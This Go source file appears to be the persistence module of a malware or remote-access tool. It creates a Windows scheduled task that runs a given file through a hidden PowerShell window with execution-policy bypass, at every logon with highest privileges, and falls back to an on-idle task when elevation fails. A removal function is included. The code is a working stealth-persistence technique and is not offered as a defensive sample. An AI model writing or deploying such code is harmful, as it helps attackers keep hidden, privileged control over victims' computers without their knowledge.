package persistence

import (
	"fmt"

	"github.com/horobimasu/gotils"
)

func AddToScheduler(filePath string) error {
	command := fmt.Sprintf(
		"powershell -nop -w hidden -ep bypass -c \"& '%s'\"",
		filePath,
	)

	gotils.RunProgram(
		"schtasks", "/change",
		"/tn", getPersistenceName(_PERSISTENCE_NAME_SCHEDULER),
		"/enable",
	)

	err := gotils.RunProgram(
		"schtasks", "/create", "/f",
		"/rl", "HIGHEST",
		"/sc", "ONLOGON",
		"/tn", getPersistenceName(_PERSISTENCE_NAME_SCHEDULER),
		"/tr", command,
	)

	if err == nil {
		return nil
	}

	return gotils.RunProgram( // best we can do without elevation i think
		"schtasks", "/create", "/f",
		"/sc", "ONIDLE",
		"/i", "1",
		"/tn", getPersistenceName(_PERSISTENCE_NAME_SCHEDULER),
		"/tr", command,
	)
}

func RemoveFromScheduler() error {
	return gotils.RunProgram(
		"schtasks", "/delete", "/f",
		"/tn", getPersistenceName(_PERSISTENCE_NAME_SCHEDULER),
	)
}
